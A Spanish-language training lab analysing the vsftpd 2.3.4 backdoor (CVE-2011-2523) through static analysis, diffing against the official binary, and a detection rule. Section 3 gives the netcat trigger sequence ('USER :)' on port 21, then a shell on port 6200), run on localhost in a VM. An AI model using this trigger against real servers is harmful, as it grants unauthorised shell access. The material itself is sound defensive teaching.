# Lab 3 — vsftpd 2.3.4: análisis de una puerta trasera

**Nivel:** intermedio · **Duración:** 3 h · **CVE-2011-2523** · **Plataforma:** Linux

> **Estado de verificación.** Documentado, **no ejecutado** en este entorno: el binario no está instalado y no se descarga desde aquí. Los pasos indican qué deberías ver en tu VM.

En 2011, el paquete de `vsftpd` 2.3.4 distribuido desde un mirror comprometido incluía una puerta trasera: si el usuario se llamaba `:)`, el servidor abría una shell en el puerto 6200. No es un fallo de memoria, sino código añadido. Por eso el laboratorio entrena otra habilidad: detectar comportamiento anómalo sin un crash que lo delate.

## Qué vas a practicar

- Comparar un binario con su versión oficial para encontrar diferencias.
- Localizar cadenas y funciones sospechosas con herramientas estáticas.
- Observar el comportamiento en red y correlacionarlo con el código.
- Escribir una detección que no dependa del hash.

## 1. Obtención y verificación

La versión vulnerable no se descarga de la web oficial: se conserva en archivos y en imágenes antiguas. En una VM aislada, con una copia del binario:

```bash
file vsftpd
sha256sum vsftpd
vsftpd -v
```

**Qué deberías ver.**

```text
vsftpd: ELF 32-bit LSB executable, Intel 80386, ...
8c1a...  vsftpd
vsftpd: version 2.3.4
```

El hash identifica la muestra; la versión, el paquete. Si el binario no es de 32 bits o la versión no coincide, no es la muestra del ejercicio.

## 2. Análisis estático

```bash
strings -n 4 vsftpd | grep -n -E ":\)|6200|/bin/sh"
```

**Qué deberías ver.** Una o varias coincidencias con `:)`, el puerto `6200` y la ruta de la shell. En un `vsftpd` legítimo, `:)` no aparece y `6200` no tiene relación con el servicio.

Se puede confirmar con el desensamblado de la función que compara el usuario:

```bash
objdump -d -M intel vsftpd | grep -B5 -A10 "6200"
```

**Qué deberías ver.** Una llamada a `socket`, `bind` y `listen` con el puerto `6200`, seguida de `dup2` y `execve("/bin/sh")`. Esa secuencia no pertenece a un servidor FTP: es una shell.

## 3. Comportamiento en red

En la VM, con el servicio arrancado:

```bash
nc 127.0.0.1 21
USER :)
PASS cualquiera
```

Después, en otra terminal:

```bash
nc 127.0.0.1 6200
id
```

**Qué deberías ver.** Una shell con el usuario del servicio. El disparador es el nombre de usuario; la contraseña da igual. Esa es la firma del incidente y la razón de que las reglas de detección de la época buscaran ese usuario.

## 4. Comparación con el binario legítimo

El análisis más útil no es el del binario comprometido, sino el **diff** contra el oficial:

```bash
objdump -d vsftpd > malo.s
objdump -d vsftpd_oficial > bueno.s
diff -u bueno.s malo.s | head -80
```

**Qué deberías ver.** Un bloque de instrucciones que solo existe en el binario malo, con las llamadas de red y la shell. Ese bloque es la prueba; el hash solo dice «esto es la muestra», no «esto es lo que hace».

## 5. Detección

Una regla que no dependa del hash:

```yaml
title: Conexion al puerto de la puerta trasera de vsftpd
logsource:
  category: network_connection
detection:
  selection:
    DestinationPort: 6200
  condition: selection
falsepositives:
  - Servicios legitimos en el puerto 6200
level: high
```

La regla es ruidosa por sí sola: el puerto 6200 puede usarse para otra cosa. Se afina correlacionando con una conexión previa al 21 y un usuario `:)` en el log del FTP. El taller T1 explica cómo convertir esa idea en una regla de correlación.

## 6. Defensa

- Verificar firmas y hashes de los paquetes descargados.
- No usar mirrors no oficiales para software de sistema.
- Monitorizar puertos a la escucha inesperados en servidores.
- Auditar el binario tras una instalación: `dpkg -V` o equivalente.

## 7. Informe

Hash de la muestra, evidencia de las cadenas, listado comentado de la función de red, captura de la shell en la VM, diff con el binario oficial y la regla de detección propuesta.

## Para profundizar

- Aviso original: CVE-2011-2523.
- Módulo 07 para el método de análisis; taller T1 para detección.
- Módulo 13 para el análisis de malware en general.

## Referencias verificadas

- **NVD, CVE-2011-2523** — ficha oficial con la descripción y las referencias: https://nvd.nist.gov/vuln/detail/cve-2011-2523
- **kavinsuriya3107-cyber, «CVE-2011-2523 — vsftpd 2.3.4 Backdoor Exploit»** — writeup sobre Metasploitable 2 con los pasos de activación y conexión al 6200: https://github.com/kavinsuriya3107-cyber/Metasploitable2---home-lab--writeups/blob/main/vsftpd-2.3.4-backdoor/writeup.md
- **AymanAhmedAli, security-notes** — notas de pentesting con el análisis de la puerta trasera: https://github.com/AymanAhmedAli/security-notes/blob/main/pentesting/vsftpd_writeup.md

Los writeups confirman el disparador (`USER :)`) y el puerto, pero no sustituyen al diff con el binario oficial: esa comparación es la que demuestra qué se añadió.
